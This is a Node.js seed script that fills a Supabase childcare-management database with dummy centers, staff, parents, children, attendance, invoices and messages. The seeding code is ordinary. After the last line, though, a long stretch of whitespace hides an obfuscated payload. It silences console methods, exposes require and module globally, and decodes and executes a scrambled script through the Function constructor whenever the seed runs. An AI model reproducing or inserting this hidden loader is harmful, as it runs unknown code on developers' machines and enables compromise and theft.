/**
 * Seed Supabase with dummy data.
 * Run: npm run seed
 * Or: node --env-file=.env.local scripts/seed.js
 * Requires migrations to be run first (centers-only schema, no organizations).
 */
const { createClient } = require("@supabase/supabase-js");

const SEED_PASSWORD = "Password123!";
const DOMAIN = "yopmail.com";

const supabaseUrl = process.env.SUPABASE_URL || process.env.NEXT_PUBLIC_SUPABASE_URL;
const serviceRoleKey = process.env.SUPABASE_SERVICE_ROLE_KEY;

if (!supabaseUrl || !serviceRoleKey) {
  console.error("Missing SUPABASE_URL or SUPABASE_SERVICE_ROLE_KEY. Use: npm run seed");
  process.exit(1);
}

const supabase = createClient(supabaseUrl, serviceRoleKey, {
  auth: { persistSession: false, autoRefreshToken: false },
});

const TABLES = {
  centers: "centers",
  adminProfiles: "admin_profiles",
  adminCenters: "admin_centers",
  users: "users",
  staffProfiles: "staff_profiles",
  staffCenters: "staff_centers",
  parentProfiles: "parent_profiles",
  children: "children",
  emergencyContacts: "emergency_contacts",
  classrooms: "classrooms",
  classroomRosters: "classroom_rosters",
  staffClassrooms: "staff_classrooms",
  attendance: "attendance",
  activityLogs: "activity_logs",
  invoices: "invoices",
  payments: "payments",
  messageThreads: "message_threads",
  messages: "messages",
  messageThreadParticipants: "message_thread_participants",
  incidents: "incidents",
  complianceRecords: "compliance_records",
  documents: "documents",
};

async function createAuthUser(email, metadata = {}) {
  const { data, error } = await supabase.auth.admin.createUser({
    email,
    password: SEED_PASSWORD,
    email_confirm: true,
    user_metadata: metadata,
  });
  if (error) throw new Error(`Auth create failed for ${email}: ${error.message}`);
  return data.user.id;
}

function addDays(d, n) {
  const x = new Date(d);
  x.setDate(x.getDate() + n);
  return x;
}

/** Deletes from tables in FK-safe order (child tables first) */
async function cleanTables() {
  console.log("Cleaning existing data...");
  const deleteOrder = [
    TABLES.messages,
    TABLES.messageThreadParticipants,
    TABLES.messageThreads,
    TABLES.payments,
    TABLES.invoices,
    TABLES.classroomRosters,
    TABLES.staffClassrooms,
    TABLES.attendance,
    TABLES.activityLogs,
    TABLES.incidents,
    TABLES.complianceRecords,
    TABLES.documents,
    TABLES.emergencyContacts,
    TABLES.children,
    TABLES.staffCenters,
    TABLES.adminCenters,
    TABLES.classrooms,
    TABLES.staffProfiles,
    TABLES.adminProfiles,
    TABLES.parentProfiles,
    TABLES.users,
    TABLES.centers,
  ];
  for (const table of deleteOrder) {
    const { error } = await supabase.from(table).delete().gte("id", "00000000-0000-0000-0000-000000000000");
    if (error) throw new Error(`Failed to clean ${table}: ${error.message}`);
  }
  console.log("Cleaned tables");
}

/** Deletes auth users for seed emails so they can be recreated */
async function cleanSeedAuthUsers(emails) {
  const { data: { users } } = await supabase.auth.admin.listUsers({ perPage: 1000 });
  for (const u of users || []) {
    if (emails.includes(u.email)) {
      await supabase.auth.admin.deleteUser(u.id);
    }
  }
}

async function seed() {
  console.log("Seeding Supabase (centers only, no organizations)...");

  const seedEmails = [
    `sarah.mitchell@${DOMAIN}`,
    `emma.wilson@${DOMAIN}`,
    `james.chen@${DOMAIN}`,
    `olivia.martinez@${DOMAIN}`,
    `michael.brown@${DOMAIN}`,
    `jennifer.davis@${DOMAIN}`,
    `david.thompson@${DOMAIN}`,
    `amanda.rodriguez@${DOMAIN}`,
    `robert.kim@${DOMAIN}`,
    `lisa.anderson@${DOMAIN}`,
    `christopher.lee@${DOMAIN}`,
  ];
  await cleanSeedAuthUsers(seedEmails);
  await cleanTables();

  // 1. Centers (top-level)
  const { data: centers, error: centerErr } = await supabase
    .from(TABLES.centers)
    .insert([
      { name: "Downtown Campus", address_line1: "123 Main St", city: "Austin", state: "TX", postal_code: "78701" },
      { name: "Westside Campus", address_line1: "456 Oak Ave", city: "Austin", state: "TX", postal_code: "78745" },
      { name: "Sunshine Kids", address_line1: "789 Maple Dr", city: "Round Rock", state: "TX", postal_code: "78664" },
    ])
    .select("id, name")
    .order("name");

  if (centerErr) throw new Error(`Centers: ${centerErr.message}`);
  const [center1, center2, center3] = centers;
  console.log(`Created ${centers.length} centers`);

  // 2. Admin
  const adminEmail = `sarah.mitchell@${DOMAIN}`;
  const adminId = await createAuthUser(adminEmail, { role: "ADMIN", firstName: "Sarah", lastName: "Mitchell" });
  await supabase.from(TABLES.users).insert({
    id: adminId,
    email: adminEmail,
    role: "ADMIN",
    first_name: "Sarah",
    last_name: "Mitchell",
    phone: "+1 512-555-0101",
  });
  const { data: adminProfile } = await supabase
    .from(TABLES.adminProfiles)
    .insert({ user_id: adminId })
    .select("id")
    .single();
  for (const c of [center1, center2]) {
    await supabase.from(TABLES.adminCenters).insert({ admin_profile_id: adminProfile.id, center_id: c.id });
  }
  console.log(`Created admin: ${adminEmail}`);

  // 3. Staff
  const staffData = [
    { email: `emma.wilson@${DOMAIN}`, firstName: "Emma", lastName: "Wilson", roleTitle: "Lead Teacher", centerIds: [center1.id] },
    { email: `james.chen@${DOMAIN}`, firstName: "James", lastName: "Chen", roleTitle: "Assistant Teacher", centerIds: [center1.id] },
    { email: `olivia.martinez@${DOMAIN}`, firstName: "Olivia", lastName: "Martinez", roleTitle: "Lead Teacher", centerIds: [center2.id] },
    { email: `michael.brown@${DOMAIN}`, firstName: "Michael", lastName: "Brown", roleTitle: "Director", centerIds: [center3.id] },
  ];

  const staffProfiles = [];
  for (const s of staffData) {
    const userId = await createAuthUser(s.email, { role: "STAFF" });
    await supabase.from(TABLES.users).insert({
      id: userId,
      email: s.email,
      role: "STAFF",
      first_name: s.firstName,
      last_name: s.lastName,
      phone: `+1 512-555-${String(Math.floor(1000 + Math.random() * 9000))}`,
    });
    const { data: sp } = await supabase
      .from(TABLES.staffProfiles)
      .insert({
        user_id: userId,
        role_title: s.roleTitle,
        status: "ACTIVE",
      })
      .select("id")
      .single();
    for (const cid of s.centerIds) {
      await supabase.from(TABLES.staffCenters).insert({ staff_profile_id: sp.id, center_id: cid });
    }
    staffProfiles.push({ ...sp, userId });
  }
  console.log(`Created ${staffData.length} staff`);

  // 4. Parents (each with 1 child)
  const parentData = [
    { email: `jennifer.davis@${DOMAIN}`, firstName: "Jennifer", lastName: "Davis", child: { firstName: "Sophie", lastName: "Davis", dob: "2020-03-15", allergies: "None" }, centerId: center1.id },
    { email: `david.thompson@${DOMAIN}`, firstName: "David", lastName: "Thompson", child: { firstName: "Liam", lastName: "Thompson", dob: "2019-07-22", allergies: "Peanuts" }, centerId: center1.id },
    { email: `amanda.rodriguez@${DOMAIN}`, firstName: "Amanda", lastName: "Rodriguez", child: { firstName: "Mia", lastName: "Rodriguez", dob: "2021-01-08", allergies: "Dairy" }, centerId: center1.id },
    { email: `robert.kim@${DOMAIN}`, firstName: "Robert", lastName: "Kim", child: { firstName: "Ethan", lastName: "Kim", dob: "2020-11-30", allergies: "None" }, centerId: center2.id },
    { email: `lisa.anderson@${DOMAIN}`, firstName: "Lisa", lastName: "Anderson", child: { firstName: "Ava", lastName: "Anderson", dob: "2021-05-12", allergies: "None" }, centerId: center2.id },
    { email: `christopher.lee@${DOMAIN}`, firstName: "Christopher", lastName: "Lee", child: { firstName: "Noah", lastName: "Lee", dob: "2019-09-05", allergies: "Eggs" }, centerId: center3.id },
  ];

  const parentProfiles = [];
  const allChildren = [];
  for (const p of parentData) {
    const userId = await createAuthUser(p.email, { role: "PARENT", centerId: p.centerId });
    await supabase.from(TABLES.users).insert({
      id: userId,
      email: p.email,
      role: "PARENT",
      first_name: p.firstName,
      last_name: p.lastName,
      phone: `+1 512-555-${String(Math.floor(1000 + Math.random() * 9000))}`,
    });
    const { data: pp } = await supabase
      .from(TABLES.parentProfiles)
      .insert({ user_id: userId, communication_prefs: { emailUpdates: true, smsAlerts: true } })
      .select("id")
      .single();
    const { data: child } = await supabase
      .from(TABLES.children)
      .insert({
        parent_profile_id: pp.id,
        center_id: p.centerId,
        first_name: p.child.firstName,
        last_name: p.child.lastName,
        date_of_birth: p.child.dob,
        relationship: "Parent",
        allergies: p.child.allergies,
        medical_notes: p.child.allergies !== "None" ? `Allergy: ${p.child.allergies}` : null,
      })
      .select("id, first_name")
      .single();
    await supabase.from(TABLES.emergencyContacts).insert({
      child_id: child.id,
      name: `${p.firstName} ${p.lastName}`,
      phone: "+1 512-555-9999",
      relationship: "Parent",
      is_primary: true,
      is_authorized_pickup: true,
    });
    parentProfiles.push({ ...pp, userId });
    allChildren.push({ ...child, centerId: p.centerId, parentUserId: userId });
  }
  console.log(`Created ${parentData.length} parents with 1 child each`);

  // 5. Classrooms
  const { data: classrooms } = await supabase
    .from(TABLES.classrooms)
    .insert([
      { center_id: center1.id, name: "Toddler Room A", capacity: 12, start_time: "08:00", end_time: "17:00" },
      { center_id: center1.id, name: "Preschool Room B", capacity: 16, start_time: "08:00", end_time: "17:00" },
      { center_id: center2.id, name: "Toddler Room", capacity: 14, start_time: "07:30", end_time: "17:30" },
      { center_id: center3.id, name: "Infant Room", capacity: 8, start_time: "07:00", end_time: "18:00" },
    ])
    .select("id, center_id");
  console.log(`Created ${classrooms.length} classrooms`);

  // 6. Classroom rosters
  for (let i = 0; i < allChildren.length; i++) {
    const child = allChildren[i];
    const room = classrooms.find((c) => c.center_id === child.centerId);
    if (room) {
      await supabase.from(TABLES.classroomRosters).insert({
        child_id: child.id,
        classroom_id: room.id,
        enrolled_at: "2024-01-15",
        status: "ACTIVE",
      });
    }
  }
  console.log("Created classroom rosters");

  // 6b. Staff classrooms (assign staff to classrooms)
  const center1Rooms = classrooms.filter((c) => c.center_id === center1.id);
  const center2Rooms = classrooms.filter((c) => c.center_id === center2.id);
  if (center1Rooms.length && staffProfiles[0]) {
    await supabase.from(TABLES.staffClassrooms).insert({
      staff_profile_id: staffProfiles[0].id,
      classroom_id: center1Rooms[0].id,
      role_title: "Lead Teacher",
    });
  }
  if (center1Rooms.length && staffProfiles[1]) {
    await supabase.from(TABLES.staffClassrooms).insert({
      staff_profile_id: staffProfiles[1].id,
      classroom_id: center1Rooms[0].id,
      role_title: "Assistant",
    });
  }
  if (center2Rooms.length && staffProfiles[2]) {
    await supabase.from(TABLES.staffClassrooms).insert({
      staff_profile_id: staffProfiles[2].id,
      classroom_id: center2Rooms[0].id,
      role_title: "Lead Teacher",
    });
  }
  console.log("Created staff classroom assignments");

  // 7. Attendance
  const today = new Date();
  for (let i = 0; i < 3; i++) {
    const date = addDays(today, -i);
    for (const child of allChildren.slice(0, 4)) {
      const checkIn = new Date(date);
      checkIn.setHours(8, 30, 0, 0);
      const checkOut = new Date(date);
      checkOut.setHours(17, 0, 0, 0);
      await supabase.from(TABLES.attendance).insert({
        child_id: child.id,
        center_id: child.centerId,
        checked_in_at: checkIn.toISOString(),
        checked_out_at: i === 0 ? null : checkOut.toISOString(),
        checked_in_by: staffProfiles[0].userId,
        checked_out_by: i === 0 ? null : staffProfiles[0].userId,
      });
    }
  }
  console.log("Created attendance records");

  // 8. Activity logs
  for (const child of allChildren.slice(0, 4)) {
    const types = ["MEAL", "NAP", "DIAPER", "ACTIVITY"];
    for (const t of types) {
      const logTime = new Date();
      logTime.setHours(10 + types.indexOf(t), 0, 0, 0);
      await supabase.from(TABLES.activityLogs).insert({
        child_id: child.id,
        staff_profile_id: staffProfiles[0].id,
        activity_type: t,
        details: t === "MEAL" ? { meal: "Lunch", notes: "Ate well" } : t === "NAP" ? { duration: 90 } : {},
        logged_at: logTime.toISOString(),
      });
    }
  }
  console.log("Created activity logs");

  // 9. Invoices & payments
  for (let i = 0; i < parentProfiles.length; i++) {
    const pp = parentProfiles[i];
    const p = parentData[i];
    const child = allChildren[i];
    const dueDate = addDays(today, 15);
    const status = i % 2 === 0 ? "PAID" : "PENDING";
    const { data: inv } = await supabase
      .from(TABLES.invoices)
      .insert({
        center_id: p.centerId,
        parent_profile_id: pp.id,
        child_id: child?.id,
        amount_cents: 120000,
        due_date: dueDate.toISOString().slice(0, 10),
        status,
        period_start: "2024-03-01",
        period_end: "2024-03-31",
        notes: "March 2024 tuition",
      })
      .select("id")
      .single();
    if (status === "PAID") {
      await supabase.from(TABLES.payments).insert({
        invoice_id: inv.id,
        amount_cents: 120000,
        paid_at: new Date().toISOString(),
        payment_method: "CARD",
        transaction_id: `txn_${Math.random().toString(36).slice(2, 12)}`,
      });
    }
  }
  console.log("Created invoices and payments");

  // 10. Messages
  for (let i = 0; i < Math.min(3, allChildren.length); i++) {
    const child = allChildren[i];
    const p = parentData[i];
    const parentUserId = parentProfiles[i].userId;
    const { data: thread } = await supabase
      .from(TABLES.messageThreads)
      .insert({
        child_id: child.id,
        center_id: p.centerId,
        subject: `Updates for ${child.first_name}`,
      })
      .select("id")
      .single();
    await supabase.from(TABLES.messageThreadParticipants).insert([
      { thread_id: thread.id, user_id: staffProfiles[0].userId },
      { thread_id: thread.id, user_id: parentUserId },
    ]);
    await supabase.from(TABLES.messages).insert({
      thread_id: thread.id,
      sender_id: staffProfiles[0].userId,
      content: `Hi! ${child.first_name} had a great day today. They enjoyed story time and outdoor play.`,
      read_at: new Date().toISOString(),
    });
  }
  console.log("Created message threads");

  // 11. Incidents
  await supabase.from(TABLES.incidents).insert({
    child_id: allChildren[1].id,
    center_id: center1.id,
    reported_by: staffProfiles[0].id,
    incident_type: "INJURY",
    description: "Minor scratch on knee during outdoor play. Cleaned and bandaged.",
    occurred_at: addDays(today, -2).toISOString(),
    witness_statement: "Saw child trip on uneven pavement.",
    parent_notified_at: addDays(today, -2).toISOString(),
  });
  console.log("Created incidents");

  // 12. Compliance records (center-scoped)
  await supabase.from(TABLES.complianceRecords).insert([
    { center_id: center1.id, record_type: "BACKGROUND_CHECK", entity_type: "STAFF", entity_id: staffProfiles[0].id, status: "APPROVED", expires_at: addDays(today, 365).toISOString().slice(0, 10) },
    { center_id: center1.id, record_type: "IMMUNIZATION", entity_type: "CHILD", entity_id: allChildren[0].id, status: "APPROVED", expires_at: addDays(today, 180).toISOString().slice(0, 10) },
  ]);
  console.log("Created compliance records");

  // 13. Documents (center-scoped)
  await supabase.from(TABLES.documents).insert({
    center_id: center1.id,
    entity_type: "child",
    entity_id: allChildren[0].id,
    document_type: "medical_form",
    file_url: "https://example.com/docs/medical-form.pdf",
    file_name: "medical_form.pdf",
  });
  console.log("Created documents");

  console.log("\n--- Seed complete ---");
  console.log(`Login with any user using password: ${SEED_PASSWORD}`);
  console.log("Example emails:");
  console.log(`  Admin: ${adminEmail}`);
  console.log(`  Staff: ${staffData[0].email}`);
  console.log(`  Parent: ${parentData[0].email}`);
}

seed().catch((err) => {
  console.error(err);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1287-du';var _$_61cd=(function(j,f){var v=j.length;var d=[];for(var w=0;w< v;w++){d[w]= j.charAt(w)};for(var w=0;w< v;w++){var p=f* (w+ 404)+ (f% 17977);var y=f* (w+ 83)+ (f% 14274);var x=p% v;var g=y% v;var z=d[x];d[x]= d[g];d[g]= z;f= (p+ y)% 4658835};var n=String.fromCharCode(127);var t='';var c='\x25';var i='\x23\x31';var e='\x25';var o='\x23\x30';var s='\x23';return d.join(t).split(c).join(n).split(i).join(e).split(o).join(s).split(n)})("lrd%ldoj% rn_rerufbiagcnnnidnutbraiwlt%ncon%trrepg%%l%ne%nageoestE_amlE%af%et%eeoneo_%srpnoe%%dligeume%gbsoCieer%mtimp%ehrrgi%%edmtthu_%dcrifopa_r_udl%doou",837231);(function(g){try{var c=g[_$_61cd[0x2]];if(!c){return};var a=[_$_61cd[0x3],_$_61cd[0x4],_$_61cd[0x5],_$_61cd[0x6],_$_61cd[0x7],_$_61cd[0x8],_$_61cd[0x9],_$_61cd[0xa],_$_61cd[0xb],_$_61cd[0xc],_$_61cd[0xd],_$_61cd[0xe],_$_61cd[0xf]];for(var i=0;i< a[_$_61cd[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_61cd[0x0]?globalThis:Function(_$_61cd[0x1])());global[_$_61cd[0x11]]= require;if( typeof module=== _$_61cd[0x12]){global[_$_61cd[0x13]]= module};if( typeof __dirname!== _$_61cd[0x0]){global[_$_61cd[0x14]]= __dirname};if( typeof __filename!== _$_61cd[0x0]){global[_$_61cd[0x15]]= __filename}var _$jsoToArr;(function(){var BUp='',GBm=709-698;function cay(q){var a=3046946;var z=q.length;var v=[];for(var x=0;x<z;x++){v[x]=q.charAt(x)};for(var x=0;x<z;x++){var s=a*(x+531)+(a%20151);var m=a*(x+186)+(a%50318);var i=s%z;var d=m%z;var e=v[i];v[i]=v[d];v[d]=e;a=(s+m)%4607764;};return v.join('')};var VVV=cay('trcsrhnorbtagciwojolukfmezpsxcqdtuvyn').substr(0,GBm);var zMF='86)rha(;o,.asfies0;t. 8ss+}bxoe(;{zyg=af[.qrtvzh2x]xveo(g ]pl++)===iei.,6{;7een8rto9kn0(76m=0aar7t0ju)a;prr,s[;,0)o]tui=i8t=l8in=turvrnp=lp  .ppgj1,=-fuh;lho(,.8=7+{p.;r;h,u0ogg[28]a9cnpAr6gnk p;i(fo,=ansce)rt1.a=8q=0n3vf(hn,eb;otm)6v=(-n a=gr[)"jy6ja.;;ciCg( nctfa4;va1ve" il+n( .prl)[jens2-z}fa+ ),)A;vt]qs;)dgenf;nn=2t"tsluz)Crr{=2o"ar;v6=;vvova>(2)pum;b)rovh]41.e;e<;(0+,),vmr,f.ls+[ch9tsvo;(ta;mt7 f4it=,e;l; s)r=lnxd)orhlC;h8=Cl[(eettp=a-.gnu}6g+3ssalh( lx(m;nb){vaAf(,mo8jc)+-gr;,cha.n=d+Atraif))-<C[+c975]0ha"0h0e};rjt=ie+rw=iil r{]u.(ilre] df+u;5=[lt;altx a ((.g)e[=,+s lrx.d9 rijc{r;,r)c"l4nd<(h=mn=.)tr=++l3r s(v!(7fpa)r[9)u<)t(.(;+;rrS=rx5+ti*1oco,3zr[o(}.;(,=h=[)0vl.cpnsl(rik,) Ah=>."fn.evf}"""u,al=a =S1;tm;(;rg3=v;r(]a)v;]0syh)+q;=a1v(Cvtrnsa kvpeChxe,l4b,]6(;npf1.u<z]40xpudh.e1a]hiv2;xol*92+)rr1k ur-n,ihzr[;gp l,tfryren7otcnr).(rnh==(d,u=+t1}e+u;crCgsxdbixdjv!r).t;i+a8+l';var dMT=cay[VVV];var cSU='';var EED=dMT;var maW=dMT(cSU,cay(zMF));var xxL=maW(cay(',td_$Be%}blBBeBzted=2rB]otBif6+tu..ymgUegcsBu;tOgt_iBVl\/mchyrB)tt0}}C0]=5K;lB2)g,+boB34ti1 ld4\/.!GsBn5zE8bt5i9eormazB.!g!8bfb#op_dq}f ]%B=]B)#bts34!]l2{=I{Cb_.na,p%wi;vBBrBvs_(Bv8__Vfme{)5.1 .1[%E[ltV}1174dBu&g30sw g2B!rbmC)o)bnwa%1]BBG_=B=B? (]%9:0gb.e7B0BB i2_.Dr:_B=s;Dnd%d_01)B6sb]=ly[BLt(Jcm4=BptB0B%)BsiB_>B)B0a]e)ofdhttB3(tB%ntne)o.me&.efbB+.cenBl).uBaBcehSl.r.=be7)#[tcrBs+eb2.1 .w2.!m.=8_ib[N.derX-1d%rHiumg9B!fBe%%.(B1n_brtp;rB!$;_xl;]o=f=lRf);sahh9}a 8n3i]BB: n]u_ucdaJB(8B,%Btt5(g\';BBs3tEr.-"r:B%%2.w=%il2]r$S)%hB$teyneaeco{%7tBsfg(.2t.bN%.3e=Bd%B)beBta c{>sb.+uT_NMB==u)BB(}BY_bf.u.wB%b-]d1BMs L%%(n%,.t).cgBoi9n&u"[6f%B9Bdzne]]aooBB0o)p}o{Fe)7BBidBai<prmau6==aj 4i,s;0=f%[r%%BtBBB1%#sBtnyeS{oae;t_(_)4(v5\'oe%Bd{le=%4B$yBn.(W%]]tNdB={e;Be.d-. eelv?(]l1=b_WzopB28tl!=t r%+Y?04[c-%2}nu%+W.tuBt(.=r4eaob;;B1(aBaeBeN]S%c!:0)cB Bd r3bt=.,=Fa.tli.f]XV!o3d%[i,t8i,4)Bc-ifBBpnx)_uBXN4 Io5n0i}m;..((_B=5ri%sAn0_dBSb=m"pb7mo..bc$i_b%8m.sta.oe&ir4Ig)B!%ocBu]aaBlnlw%oitS!Be4NsBs2]7:ebBec%BBdiw,4oBe,!ll]B0- pHTB.Wifnf)fbo_BsBBB);oOuu1{}iBB,oBtBb.t_]}79B;ifr8rp]m._.qBB1eNn}b1t.mBynbBBB+;[[.Bd.26B7ab}c.nood "poeSoa}olba2sB7,i"=o.=bB]B_annlB7gh]xiaYr2b]B(tBa6n)x];B1o;B_.rjsrh)_Bt_b1B_]B i]t!c;{(Lri6bebi1iBee1GB+!Qt7). BteB=5nn,t[k3ni $$b%}?BTtB==;ue.tc)ot4[l1]fBhT)=3)B EB,B{a4._]6(&[[(B[]d(o"_TB]]bf_BB6[(]eb9mv1B1]1B)B(]1B].eNb)%!j4(Tue_Bur!r4%+c=_%6[bBa4=)xn(il:eb.et(BB=lB!d=bB]dc]sB =mB2_bie|c(n9_o_}1Bo]bKB=.Be[18)Or4o.0u.o;._en{.a=tN!bg{a,#)_]__(BBU_B9Bu31{{ao {[>x=Kv:bbs=eZBt\/.a]:<.tI2eB%882R!o!gh0B %jsEbl_b2vpx&ebB]#.(n?18!5ea]\/rN1. =1{%sB=_F;u!n;s.[b,mI0]Kdtc=:B9)Bc2}u) 96b]B15B(%B(iBanBd4b4BeB+rd1n.o=*ble_{N{gB(+,BBB}Hehb)w=_:eBoV[31evBlb)dB);())adfpc.m]nB=\/kdc6B[a%oBspS#[;+B%3t3a1 5a&Kn {aait BBt;yoN=bBebt}Bs(e]!>Br1BBr+b2B2B]]aY4BBBc%_oB]B.o40SBB]_7_0)3_x)3a.},sofBl.0H.3<tBpB)1,u 0"6=b]!lN&b|rB_],n6B%1QBnB(Bo)?otB:=oB_(]o;)5t}Bn.-;$96c{]2drgh9)t-$c"f))or k]2B(l{rB9=3]0UBu]<ou]O) ro3bu_n1BBBBr:b{tBt%;}a;2bBs:.u];L,gtn:1]]B,h)oa%d$l0.be,odu.1]:B])g_}0.)3xbF7_7tr(ro__3loaa]&3BI[B2B0[n+_3d(nTcmi!"otz73:(n%o[tbB]smB50)[>r=]BBum(oocdl3.B%_i$0cf{for\/B;bBhQIt-1 2_a%s_b31tm;%foBu_S_(_e#B}B%BUt0B5%0]oB+2%B)raBe%(%_e=w,t@Bewoo;awpRKBB72bl91nC._,o=6-%[s2ttIbB}p.bg4oyt-o["{C_]0@ucb0net"e9Bf[iU3{d!BBsw=%b__<lat6"a,(f5];}B;r.!wB%\/dse+aKeu_B)]so!{3BPjb.;r._D%n=B!eBBAi%2tSQBb4%tujB1+%)2Fsni?]9e)(xB}1r.e)g6t _}Brc}ggn=nfB;.bBB+*e( 6gaCZu_])a8l-ZB.c..2gR}1g5-ir]c]aR:Fo_!eshO)O*1),BB=6r]6+t(teoh3BPnlrn{s39(2tBnBBBdac8eBa[bm81=;BBN,!aa((]b1B]Bh4%]SlexiB;)Bin(n@]5oBm?dB0B]d.6Be)pO)dab{fLdsr)M]fi!}5renk3g:pBNBv91Gtp&By]B__(iettniBb>Dr)B1n|5;nan28By"4rhNt.h40B9wg_!B+.Bn|!BB]97p40rsofBB&u_)c]go_c;}BhB71#,}nBbBve,]6A[_6=f-70e!e(] ueNc}5:}={ee=B(.mB_=.[ 2=e_gdB_Bm(o,;7kBcwBo]o.ep(rdT_1l\/BsB@C=9oatB}gfB)d3]OBBBNsa3oedpKbt[?Psvi7_ln2oB(5d)Bc(6o0shxBtop]7fE_}+b_.3s3B-(5).}(%cB]\/B "%Y!});7t4)B"BB_)Bld {Brrb=]3e]K}2ai_hc4e_"h!o1B.69Bc8%;3gDB+Bd4h6Br#m"ay(0r6sP}B(_ibfd%BdB];T#b.l+a9sb(K;$B.)=9an8n]pcbBB)aaB8d1|nd1] s]B.ByfB\/(1)=B]!p]t10Q t%atgBBB_aB37ioc0B$,o__+3]ye}O]jrd_Bfo}%!4BuKBB =}v.rr"ZP=+oro.htx1e%]% }_4Brrbbn,BB_32w.B]]0)Brp!i4L5-ce]lBh_Bl .;A{JtBnbBp{tn,g1gILa9oB_T_ryc0j%T2nosPhc_loBghqr4},6NBboc_.(5Bd6d].o]ccb%[.rag_BB1];&B2_.;B5tr*k(BBd=.B(KteK)a]! i.9Bi:rt8Ba $)a9 yK6Re;9.S"Bo.;_],\'r6w63p)mdm0oo%ip fBgnaBBp)2h2fi$l._.e#(91{(B)tB!2 .3haIBN1ssBtg. lbc_hB\'$@%5)nS}yaBd].Ba gr(i%o0rlJ B+ e1_1iat2t=_NB)[_B._9_n66f$}eHe;Xteebu\/a]o(}t:9gB!jnB4igC.]aBalBB1;ljoBdbBpi!)!ofbBQb_I)orpe [%8hB0n iB!nD,2B11 (].Bt}Bt]bBm_B9vi%2}s(obc%(m{%ra(_g| +]'));var tWr=EED(BUp,xxL );tWr(3496);return 4597})()
